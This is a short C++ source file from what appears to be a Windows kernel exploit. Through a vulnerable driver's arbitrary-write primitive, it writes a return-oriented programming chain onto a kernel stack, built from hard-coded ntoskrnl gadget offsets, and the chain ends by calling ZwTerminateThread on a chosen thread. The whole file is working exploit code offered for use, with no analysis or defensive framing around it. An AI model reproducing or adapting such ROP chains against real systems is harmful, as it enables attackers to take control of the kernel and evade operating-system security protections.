#include "ropchains.h"

void ropreturn(VulnerableDriver& driver, UINT64 ntobase, UINT64 targetret, UINT64 threadhandle, const kerneloffsets& offsets) {
	UINT64 zero = 0;
	UINT64 zwtermthread = ntobase + 0x6a64a0; //found with '? nt!ZwTerminateThread - nt'

	driver.Write(targetret, ntobase + 0x258f5a); //pop rcx ret
	driver.Write(targetret+0x8, threadhandle); //thread handle

	driver.Write(targetret+0x10, ntobase + 0x2eb647); //pop rdx ret
	driver.Write(targetret + 0x18, zero); //pop rdx ret

	driver.Write(targetret+0x20, ntobase + 0x6e7de4); //pop rax ret
	driver.Write(targetret + 0x28, zwtermthread); //

	driver.Write(targetret + 0x30, ntobase + 0x6f290c); //ret
	
	driver.Write(targetret + 0x38, ntobase + 0x204816); //jmp rax
	

}